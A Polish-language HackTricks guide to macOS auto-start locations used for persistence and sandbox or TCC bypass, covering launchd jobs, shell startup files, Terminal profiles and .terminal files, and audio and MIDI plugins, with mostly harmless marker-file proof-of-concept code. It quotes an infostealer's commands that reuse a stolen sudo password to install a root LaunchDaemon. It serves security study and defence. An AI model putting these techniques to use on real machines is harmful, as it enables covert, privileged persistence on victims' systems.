# <span class="translation-source-anchor" id="macos-auto-start"></span>Automatyczne uruchamianie w macOS

{{#include ../banners/hacktricks-training.md}}

Ta sekcja w dużej mierze opiera się na serii wpisów na blogu [**Beyond the good ol' LaunchAgents**](https://theevilbit.github.io/beyond/). Jej celem jest wskazanie lokalizacji, w których zapis pliku może doprowadzić do późniejszego wykonania kodu, zdarzenia wyzwalającego wykonanie oraz wymaganych uprawnień. Sama obecność lokalizacji nie dowodzi, że mechanizm jest włączony. Opisane poniżej lokalne kontrole przeprowadzono w systemie macOS 26.5.2 (5 października 2026 r.); nie potwierdzają one zachowania w każdej wersji macOS.

> [!NOTE]
> „Wyzwalane zapisem” nie zawsze oznacza „uruchamia się natychmiast po zapisaniu”. Niektóre lokalizacje są odczytywane dopiero przy logowaniu, uruchomieniu konkretnej aplikacji lub wykonaniu przez użytkownika określonej czynności. Możliwość zapisu ładunku do już skonfigurowanego zadania to również coś innego niż uprawnienie do zarejestrowania nowego zadania. Zanim zaczniesz polegać na danej technice, przetestuj ją na koncie tymczasowym lub w maszynie wirtualnej.

## <span class="translation-source-anchor" id="sandbox-bypass"></span>Obejście piaskownicy

> [!TIP]
> Tutaj znajdziesz lokalizacje startowe przydatne do **obejścia piaskownicy** , które pozwala po prostu wykonać coś przez **zapisanie tego w pliku** i **zaczekanie** na bardzo **powszechną** **czynność**, określony **czas** lub **czynność, którą zazwyczaj można wykonać** z poziomu piaskownicy bez uprawnień roota.

### Launchd

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>Lokalizacje

- **`/Library/LaunchAgents`**
  - **Wyzwalacz**: logowanie użytkownika (lub jawna rejestracja)
  - Wymagany root
- **`/Library/LaunchDaemons`**
  - **Wyzwalacz**: uruchomienie systemu (lub jawna rejestracja)
  - Wymagany root
- **`/System/Library/LaunchAgents`**
  - **Wyzwalacz**: logowanie użytkownika; chroniona lokalizacja systemowa Apple
- **`/System/Library/LaunchDaemons`**
  - **Wyzwalacz**: uruchomienie systemu; chroniona lokalizacja systemowa Apple
- **`~/Library/LaunchAgents`**
  - **Wyzwalacz**: ponowne zalogowanie

Nie istnieje lokalizacja `~/Library/LaunchDaemons` skanowana przez `launchd`. Zadania przypisane do konkretnego użytkownika powinny znajdować się w `~/Library/LaunchAgents`; katalog demonów systemowych to `/Library/LaunchDaemons`. [Przewodnik Apple dotyczący uruchamiania launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) opisuje skanowane lokalizacje.

> [!TIP]
> Ciekawostka: **`launchd`** ma wbudowaną listę właściwości w sekcji Mach-O `__Text.__config`, która zawiera inne dobrze znane usługi, które launchd musi uruchomić. Ponadto te usługi mogą zawierać klucze `RequireSuccess`, `RequireRun` i `RebootOnSuccess`, co oznacza, że muszą zostać uruchomione i zakończyć działanie pomyślnie.
>
> Oczywiście nie można go zmodyfikować ze względu na podpisywanie kodu.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Opis i wykorzystanie

**`launchd`** to **pierwszy** **proces** uruchamiany przez jądro OX S podczas startu i ostatni, który kończy działanie przy zamykaniu systemu. Powinien zawsze mieć **PID 1**. Ten proces będzie **odczytywał i wykonywał** konfiguracje wskazane w **plistach** **ASEP** w:

- `/Library/LaunchAgents`: agenty dla poszczególnych użytkowników zainstalowane przez administratora
- `/Library/LaunchDaemons`: demony działające w całym systemie, zainstalowane przez administratora
- `/System/Library/LaunchAgents`: agenty dla poszczególnych użytkowników dostarczane przez Apple.
- `/System/Library/LaunchDaemons`: demony działające w całym systemie, dostarczane przez Apple.

Gdy użytkownik się loguje, `launchd` ładuje plisty z katalogu `~/Library/LaunchAgents` tego użytkownika z jego uprawnieniami. Zadania są uruchamiane zgodnie z ich kluczami; samo załadowanie plisty nie oznacza natychmiastowego uruchomienia procesu.

**Główna różnica między agentami a demonami polega na tym, że agenty są ładowane po zalogowaniu użytkownika, a demony podczas uruchamiania systemu** (ponieważ niektóre usługi, takie jak ssh, muszą zostać uruchomione, zanim jakikolwiek użytkownik uzyska dostęp do systemu). Agenty mogą też korzystać z GUI, podczas gdy demony muszą działać w tle.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Każdy element `ProgramArguments` jest osobnym argumentem; `launchd` nie interpretuje pojedynczego ciągu znaków jako polecenia powłoki. Poprawiony przykład powyżej można sprawdzić pod kątem poprawności składni bez jego ładowania, używając `plutil -lint /path/to/example.plist`. Więcej informacji o `ProgramArguments`, `RunAtLoad` i `KeepAlive` można znaleźć w lokalnej dokumentacji `man launchd.plist`.

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Wyzwalacze zdarzeń plikowych w istniejących zadaniach

**Już załadowany** agent lub demon może używać `WatchPaths`, aby uruchomić zadanie po zmianie wskazanej ścieżki. `QueueDirectories` uruchamia zadanie, gdy katalog nie jest pusty; `StartOnMount` uruchamia je po zamontowaniu woluminu. [Przewodnik Apple dotyczący launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) zawiera przykłady użycia `WatchPaths` i `QueueDirectories`. Zapis do obserwowanego pliku wyzwala **już skonfigurowane zadanie**; umożliwia wykonanie dowolnego kodu tylko wtedy, gdy zapisujący może również kontrolować plik wykonywalny zadania, skrypt lub dane interpretowane przez zadanie. Samo zapisanie nowej plist poza skanowaną lub zarejestrowaną lokalizacją nie powoduje jej załadowania.

Ten samoczyszczący się PoC rejestruje **tymczasowego agenta użytkownika** o unikatowej nazwie, zmienia wyłącznie własny obserwowany plik, a następnie usuwa agenta. Został pomyślnie uruchomiony w systemie macOS 26.5.2 bez wylogowania ani ponownego uruchomienia systemu:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

Lokalne uruchomienie wyświetliło `watch fired: True`, a polecenie `bootout` zakończyło się powodzeniem. `launchctl bootstrap` jest tu używane wyłącznie w odizolowanym PoC; **nie** jest potrzebne w przypadku już załadowanego zadania. Aby bezpiecznie ocenić istniejące zadanie, odczytaj jego plistę oraz rozwiązaną ścieżkę `ProgramArguments`, a następnie sprawdź, czy można zapisywać do odpowiedniego pliku wykonywalnego lub interpretowanego, nie modyfikując go.

Zdarzają się przypadki, w których **agent musi zostać uruchomiony przed zalogowaniem użytkownika**; takie agenty nazywane są **PreLoginAgents**. Na przykład jest to przydatne do zapewnienia dostępności technologii asystujących podczas logowania. Można je również znaleźć w `/Library/LaunchAgents` (zobacz [**tutaj**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) przykład).

> [!TIP]
> Nowe pliki konfiguracyjne demonów lub agentów zostaną **załadowane po ponownym uruchomieniu albo za pomocą** `launchctl load <target.plist>` Można **także załadować pliki .plist bez tego rozszerzenia** za pomocą `launchctl -F <file>` (jednak te pliki plist nie zostaną automatycznie załadowane po ponownym uruchomieniu).\
> Można także **wyładować** za pomocą `launchctl unload <target.plist>` (wskazany przez niego proces zostanie zakończony),
>
> Aby **upewnić się** , że nie ma **niczego** (na przykład nadpisania ustawień), co **uniemożliwia** **Agentowi** lub **Daemonowi** **działanie** **uruchomienie**, wykonaj: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Wyświetl listę wszystkich agentów i demonów załadowanych przez bieżącego użytkownika:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Przykład łańcucha złośliwych LaunchDaemonów (ponowne użycie hasła)

Niedawny złodziej informacji dla macOS ponownie wykorzystał **przechwycone hasło sudo** , aby utworzyć agenta użytkownika i LaunchDaemon działający jako root:<sup>[[1]](#references)</sup>

- Zapisz pętlę agenta w `~/.agent` i nadaj jej uprawnienia do wykonywania.
- Utwórz plik plist w `/tmp/starter`, wskazujący na tego agenta.
- Ponownie użyj skradzionego hasła z `sudo -S`, aby skopiować plik do `/Library/LaunchDaemons/com.finder.helper.plist`, ustawić właściciela i grupę na `root:wheel` oraz załadować go za pomocą `launchctl load`.
- Uruchom agenta po cichu za pomocą `nohup ~/.agent >/dev/null 2>&1 &`, aby odłączyć wyjście.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Plik plist demona umieszczony w `/Library/LaunchDaemons` nie staje się bezpieczny tylko dlatego, że przypisano go użytkownikowi. `launchd` wymaga odpowiedniego właściciela i uprawnień dla zadań systemowych i może odrzucić niezabezpieczony plik plist. Demon, którego właścicielem jest root, zwykle działa jako root, chyba że jego konfiguracja wskazuje inne konto. Sprawdź wartości `UserName` i `GroupName` zadania, jego właściciela oraz diagnostykę `launchctl`; nie wnioskuj o tożsamości użytkownika wykonującego zadanie wyłącznie na podstawie nazwy właściciela pliku plist.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Więcej informacji o launchd

**`launchd`** to **pierwszy** proces w przestrzeni użytkownika uruchamiany przez **jądro**. Uruchomienie procesu musi zakończyć się **powodzeniem** , a proces **nie może zakończyć działania ani ulec awarii**. Jest on nawet **chroniony** przed niektórymi **sygnałami zabijającymi**.

Jedną z pierwszych czynności wykonywanych przez `launchd` jest **uruchomienie** wszystkich **demonów** , takich jak:

- **Demony uruchamiane według harmonogramu** :
  - `com.apple.atrun.plist` uruchamia `/usr/libexec/atrun` co `StartInterval = 30` sekund w macOS 26.5.2; jego faktyczny stan włączenia może różnić się od wartości klucza `Disabled` w pliku plist, ponieważ launchd przechowuje nadpisania osobno.
  - `com.vix.cron.plist` wywołuje `/usr/sbin/cron`, gdy w `/usr/lib/cron/tabs` znajdują się zadania. `com.apple.systemstats.daily` to inna zaplanowana usługa, a nie demon cron.
- **Demony sieciowe** , takie jak:
  - `org.cups.cups-lpd`: nasłuchuje przez TCP (`SockType: stream`) z użyciem `SockServiceName: printer`
    - SockServiceName musi być portem lub usługą z `/etc/services`
  - `com.apple.xscertd.plist`: nasłuchuje przez TCP na porcie 1640
- **Demony ścieżek** , uruchamiane po zmianie określonej ścieżki:
  - `com.apple.postfix.master`: sprawdza ścieżkę `/etc/postfix/aliases`
- **Demony powiadomień IOKit**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Port Mach:**
  - `com.apple.xscertd-helper.plist`: we wpisie `MachServices` wskazuje nazwę `com.apple.xscertd.helper`
- **Agent zdarzeń użytkownika:**
  - Różni się od poprzedniego. Powoduje, że launchd uruchamia aplikacje w odpowiedzi na określone zdarzenia. W tym przypadku głównym zaangażowanym plikiem binarnym nie jest jednak `launchd`, lecz `/usr/libexec/UserEventAgent`. Ładuje wtyczki z folderu z ograniczonym dostępem przez SIP /System/Library/UserEventPlugins/, w którym każda wtyczka wskazuje swój inicjalizator w kluczu `XPCEventModuleInitializer` albo — w przypadku starszych wtyczek — w słowniku `CFPluginFactories` pod kluczem `FB86416D-6164-2070-726F-70735C216EC0` w pliku `Info.plist`.

### <span class="translation-source-anchor" id="shell-startup-files"></span>pliki startowe powłoki

Opis: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Opis (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Przydatne do ominięcia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Trzeba jednak znaleźć aplikację z obejściem TCC, która uruchamia powłokę ładującą te pliki

#### <span class="translation-source-anchor" id="locations-1"></span>Lokalizacje

- **`~/.zshenv`** (lub nowszy skompilowany plik **`~/.zshenv.zwc`**)
  - **Wyzwalacz**: każde zwykłe wywołanie zsh, w tym nieinteraktywne `zsh -c`; `zsh -f` pomija pliki startowe użytkownika.
- **`~/.zshrc`**
  - **Wyzwalacz**: uruchomienie interaktywnej powłoki zsh.
- **`~/.zprofile`, `~/.zlogin`**
  - **Wyzwalacz**: Uruchomienie powłoki logowania zsh; te pliki są odczytywane odpowiednio przed i po `.zshrc`.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Wyzwalacz**: Otwórz terminal z powłoką zsh
  - Wymagane uprawnienia administratora
- **`~/.zlogout`**
  - **Wyzwalacz**: Normalne zakończenie powłoki logowania zsh, a nie zamknięcie dowolnego terminala lub powłoki.
- **`/etc/zlogout`**
  - **Wyzwalacz**: Zamknij terminal z powłoką zsh
  - Wymagane uprawnienia administratora
- Więcej informacji można znaleźć w: **`man zsh`**
- **`~/.bashrc`**
  - **Wyzwalacz**: Uruchom interaktywną powłokę Bash **niebędącą powłoką logowania** . Interaktywna powłoka logowania Bash odczytuje ten plik tylko wtedy, gdy plik logowania jawnie go dołącza.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Wyzwalacz**: Uruchom powłokę logowania Bash; wykonywany jest pierwszy dostępny do odczytu plik w tej kolejności. Plik `~/.profile` jest pomijany, jeśli istnieje którykolwiek z wcześniejszych plików.
- **`/etc/profile`**
  - **Wyzwalacz**: Uruchom powłokę logowania Bash; zmiana tego pliku wymaga uprawnień administratora.
- **`~/.tcshrc`** lub, jeśli nie istnieje, **`~/.cshrc`**
  - **Wyzwalacz**: Uruchom `tcsh`, w tym nieinteraktywną powłokę `tcsh -c` na tym Macu. Użytkownik musi rzeczywiście uruchomić `tcsh`; nie jest to domyślna powłoka systemu macOS.
- **`~/.login`**
  - **Wyzwalacz**: Uruchom logującą powłokę `tcsh` po jej pliku rc.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Wyzwalacz**: Oczekiwano, że wyzwalaczem będzie xterm, ale **nie jest zainstalowany** , a nawet po instalacji pojawia się ten błąd: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>Opis i wykorzystanie

Podczas uruchamiania środowiska powłoki, takiego jak `zsh` lub `bash`, **uruchamiane są określone pliki startowe**. Obecnie macOS używa `/bin/zsh` jako domyślnej powłoki. To, czy Terminal lub SSH uruchamia powłokę logowania czy interaktywną, zależy od ich konfiguracji; nie zakładaj, że każda sesja uruchamia wszystkie wymienione wyżej pliki. W macOS dostępne są również `bash` i `sh`, ale trzeba je jawnie uruchomić, aby z nich korzystać.<sup>[[2]](#references)</sup> [Dokumentacja plików startowych zsh](https://zsh.sourceforge.io/Doc/Release/Files.html) opisuje kolejność, ustawienie `ZDOTDIR` oraz regułę dotyczącą `.zwc`.

Poniższy eksperyment tylko do odczytu przeprowadzono w macOS 26.5.2 z użyciem tymczasowego katalogu `ZDOTDIR`. Pokazuje, które pliki użytkownika zostały odczytane; żaden rzeczywisty plik startowy powłoki nie został zmieniony:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

Zaobserwowana kolejność: `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` musi już wskazywać alternatywny katalog; samo zapisanie plików w dowolnym katalogu nie wystarczy.

[Dokumentacja plików startowych Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) rozróżnia powłoki logowania i interaktywne. Na maszynie testowej z macOS 26.5.2 w odizolowanym katalogu `HOME` zawierającym wszystkie cztery pliki startowe użytkownika uzyskano następujące wyniki: `bash -c` → brak, `bash -ic` → `.bashrc`, `bash -lc` i `bash -lic` → tylko `.bash_profile`. Po usunięciu `.bash_profile` powłoka logowania Bash odczytała `.bash_login`, a po usunięciu również tego pliku — `.profile`. Zmienna `BASH_ENV` może wskazać plik dla nieinteraktywnej powłoki Bash, ale musi być ustawiona w procesie, który ją uruchamia. Jawne użycie polecenia `exit` w powłoce logowania Bash może również spowodować wczytanie pliku `~/.bash_logout`.

Lokalna strona podręcznika `tcsh(1)` opisuje odrębną kolejność uruchamiania. Przy użyciu tymczasowego `HOME` polecenie `/bin/tcsh -c :` odczytało `.tcshrc` lub `.cshrc`, jeśli nie było pliku `.tcshrc`. Tymczasowa powłoka logowania `tcsh` odczytała pliki `.tcshrc` i `.login`. Testy te utworzyły i usunęły wyłącznie pliki tymczasowe.

### <span class="translation-source-anchor" id="re-opened-applications"></span>Ponownie otwierane aplikacje

> [!CAUTION]
> Włączenie wskazanego mechanizmu wykorzystania luki i wylogowanie się oraz ponowne zalogowanie, a nawet ponowne uruchomienie systemu, nie spowodowało uruchomienia aplikacji podczas testów. Aplikacja może musieć działać w chwili wykonywania tych czynności.

**Opis**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Lokalizacja

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Wyzwalacz**: ponowne uruchomienie otwiera aplikacje

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>Opis i wykorzystanie

Wszystkie aplikacje, które mają zostać ponownie otwarte, znajdują się w pliku plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Aby ponowne otwierane aplikacje uruchamiały własną aplikację, wystarczy **dodać ją do listy**.

UUID można znaleźć, wyświetlając zawartość tego katalogu lub używając `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Aby sprawdzić, które aplikacje zostaną ponownie otwarte, można użyć:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Aby **dodać aplikację do tej listy** , można użyć:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Preferencje Terminala

Opis: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Terminal uzyskuje uprawnienia FDA użytkownika, który go używa

#### <span class="translation-source-anchor" id="location-1"></span>Lokalizacja

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Wyzwalacz**: otwarcie nowego okna lub karty Terminala z użyciem profilu, którego ustawienia powłoki zawierają polecenie startowe

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>Opis i wykorzystanie

W **`~/Library/Preferences`** przechowywane są preferencje użytkownika w aplikacjach. Niektóre z nich mogą zawierać konfigurację pozwalającą **uruchamiać inne aplikacje lub skrypty**.<sup>[[5]](#references)</sup>

Na przykład Terminal może wykonać polecenie podczas uruchamiania:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Ta konfiguracja jest odzwierciedlona w pliku **`~/Library/Preferences/com.apple.Terminal.plist`** w następujący sposób:

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Jeśli odpowiedni profil zawiera polecenie startowe, a Terminal odczyta to ustawienie, nowa sesja korzystająca z tego profilu może je wykonać. [Aktualny przewodnik Apple dotyczący Terminala](https://support.apple.com/guide/terminal/trmlshll/mac) opisuje polecenie dla danego profilu: **Powłoka → Uruchamianie** . Samo otwarcie Terminala bez rozpoczęcia nowej sesji korzystającej z tego profilu nie wystarczy. Poniższe zmiany preferencji **nie** zostały wprowadzone na komputerze Mac używanym do badań.

Możesz dodać to z wiersza poleceń za pomocą:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Skrypty Terminala / inne rozszerzenia plików

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [✅](https://emojipedia.org/check-mark-button)
  - Terminal używany do uzyskania uprawnień FDA użytkownika, który go używa

#### <span class="translation-source-anchor" id="location-2"></span>Lokalizacja

- **Dowolne miejsce**
  - **Wyzwalacz**: otwarcie odpowiedniego pliku `.terminal`, `.command` lub `.tool`

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Opis i wykorzystanie

Gdy użytkownik otworzy plik ustawień **`.terminal`** , Terminal może utworzyć sesję na podstawie jego profilu; pliki wykonywalne **`.command`** i **`.tool`** również można otworzyć w Terminalu. Jest to jawne wyzwolenie przez otwarcie pliku, a nie wykonanie polecenia przez samo otwarcie Terminala. Dziedziczony dostęp TCC zależy od rzeczywistych uprawnień Terminala i wykonywanej operacji. Poniższy historyczny przykład nie został uruchomiony na komputerze Mac używanym do badań.

Wypróbuj:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Można również użyć rozszerzeń **`.command`** i **`.tool`**; pliki zawierające zwykłe skrypty powłoki również zostaną otwarte w Terminalu.

> [!CAUTION]
> Jeśli Terminal ma **pełny dostęp do dysku** , będzie mógł wykonać tę czynność (pamiętaj, że wykonane polecenie będzie widoczne w oknie Terminala).

### <span class="translation-source-anchor" id="audio-plugins"></span>Wtyczki audio

Opis: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Opis: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
- Obejście TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Możesz uzyskać dodatkowy dostęp TCC

#### <span class="translation-source-anchor" id="location-3"></span>Lokalizacja

- **`/Library/Audio/Plug-Ins/HAL`**
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: serwer Core Audio ładuje zgodny wtyczkowy moduł urządzenia HAL; ponowne uruchomienie serwera może spowodować jego ponowne wykrycie
- **`/Library/Audio/Plug-ins/Components`**
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: host audio wykrywa i tworzy instancję zainstalowanej jednostki Audio Unit
- **`~/Library/Audio/Plug-ins/Components`**
  - **Wyzwalacz**: host audio wykrywa i tworzy instancję zainstalowanej jednostki Audio Unit
- **`/System/Library/Components`**
  - Lokalizacja udostępniana przez Apple i chroniona przez system
  - **Wyzwalacz**: host audio tworzy instancję pasującego komponentu systemowego

#### <span class="translation-source-anchor" id="description"></span>Opis

Zgodnie z poprzednimi opisami można **skompilować niektóre wtyczki audio** i doprowadzić do ich załadowania.<sup>[[6]](#references)[[7]](#references)</sup>

Wtyczkowe moduły urządzeń HAL i jednostki Audio Units korzystają z odrębnych ścieżek ładowania. [Przewodnik Apple dotyczący hostowania Audio Units](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) stwierdza, że host musi znaleźć komponent i utworzyć jego instancję; samo skopiowanie go do katalogu skanowania lub ponowne uruchomienie `coreaudiod` nie dowodzi, że został wykonany. Wtyczki AUv2 działają w procesie hosta, natomiast [aktualne wytyczne Apple dotyczące Audio Units](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) mówią, że AUv3 domyślnie działa w osobnym procesie w systemie macOS. Wymogi dotyczące podpisu, piaskownicy i weryfikacji bibliotek zależą od hosta. Na badawczym komputerze Mac nie zainstalowano ani nie uruchomiono żadnej wtyczki audio.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>Sterowniki CoreMIDI (MIDIServer)

Opis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Przydatne do obejścia piaskownicy: [✅](https://emojipedia.org/check-mark-button)
  - Twój kod działa wewnątrz procesu `MIDIServer`, a nie w piaskownicy Twojej aplikacji
- Obejście TCC: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` działa we własnym profilu piaskownicy `seatbelt`

#### <span class="translation-source-anchor" id="location-4"></span>Lokalizacja

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Nie wymaga uprawnień roota (zapisywalne przez użytkownika)
  - **Wyzwalacz**: `MIDIServer` uruchamia się lub restartuje. Jest uruchamiany na żądanie, gdy dowolny proces po raz pierwszy korzysta z CoreMIDI (otwiera *Konfigurację MIDI Audio*, GarageBand, DAW lub stronę korzystającą z WebMIDI)
- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: jak wyżej

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Opis i wykorzystanie

Apple'owski `MIDIServer` (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) ładuje pakiety **sterowników** MIDI z katalogów `Audio/MIDI Drivers`. Plik binarny jest podpisany przez Apple, ale ma uprawnienie `com.apple.security.cs.disable-library-validation`, więc załaduje pakiet, który jest **niepodpisany lub podpisany ad hoc przez inny zespół**, co umożliwia wykonanie kodu w osobnym, należącym do Apple procesie **bez uprawnień roota**.<sup>[[53]](#references)</sup>

Zweryfikowano w macOS 26 (tylko do odczytu):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
